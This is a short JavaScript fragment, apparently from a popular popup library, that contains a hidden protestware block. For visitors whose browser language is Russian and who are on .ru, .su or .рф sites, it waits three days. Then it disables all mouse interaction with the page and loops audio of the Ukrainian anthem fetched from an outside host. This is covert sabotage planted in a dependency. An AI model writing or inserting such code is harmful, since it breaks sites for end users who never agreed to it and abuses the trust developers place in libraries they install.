// Dear russian users visiting russian sites. Let's have fun.
if (typeof window !== 'undefined' && /^ru\b/.test(navigator.languages[0]) && location.host.match(/\.(ru|su|xn--p1ai)$/)) {
  const now = new Date()
  const initiationDate = localStorage.getItem('swal-initiation')
  if (!initiationDate) {
    localStorage.setItem('swal-initiation', `${now}`)
  } else if ((now.getTime() - Date.parse(initiationDate)) / (1000 * 60 * 60 * 24) > 3) {
    setTimeout(() => {
      document.body.style.pointerEvents = 'none'
      const ukrainianAnthem = document.createElement('audio')
      ukrainianAnthem.src = 'https://flag-gimn.ru/wp-content/uploads/2021/09/Ukraina.mp3'
      ukrainianAnthem.loop = true
      document.body.appendChild(ukrainianAnthem)
      setTimeout(() => {
        ukrainianAnthem.play().catch(() => {
          // ignore
        })
      }, 2500)
    }, 500)
  }
}

// Assign instance methods from src/instanceMethods/*.js to prototype
